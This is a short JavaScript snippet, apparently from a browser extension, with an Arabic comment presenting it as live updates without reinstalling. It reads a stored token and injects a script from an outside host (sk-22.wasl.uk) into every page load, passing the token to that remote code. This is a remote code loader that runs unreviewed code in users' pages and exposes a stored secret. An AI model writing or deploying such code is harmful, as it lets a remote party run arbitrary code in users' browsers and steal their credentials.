// يحمّل منطق الأداة من الموقع في كل فتح للصفحة — التحديثات مباشرة بلا إعادة تثبيت.
chrome.storage.local.get('token', o => {
  const s = document.createElement('script');
  s.src = 'https://sk-22.wasl.uk/live.js?b=' + Math.floor(Date.now() / 300000);
  s.dataset.taameem = '1';
  s.dataset.token = o.token || '';
  (document.head || document.documentElement).appendChild(s);
});
